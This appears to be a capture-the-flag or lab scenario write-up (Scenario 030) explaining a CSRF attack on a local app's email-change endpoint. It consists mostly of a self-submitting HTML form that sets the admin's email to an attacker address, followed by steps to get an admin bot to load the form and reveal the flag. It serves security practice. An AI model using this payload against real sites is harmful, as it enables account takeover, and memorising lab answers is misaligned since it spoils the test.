# Scenario 030 — CSRF on email change

**Port:** 8030 · **Difficulty:** easy · **Mode:** black-box

## Exploit
Host an HTML page that auto-submits to `/account/email`:
```html
<form action="http://localhost:8030/account/email" method="POST" id="f">
  <input name="email" value="attacker@evil.com">
</form>
<script>document.getElementById('f').submit()</script>
```
Submit the URL of that page to `/report`. The admin bot loads it with admin cookies and the email is changed. `/flag-status` then returns the flag.
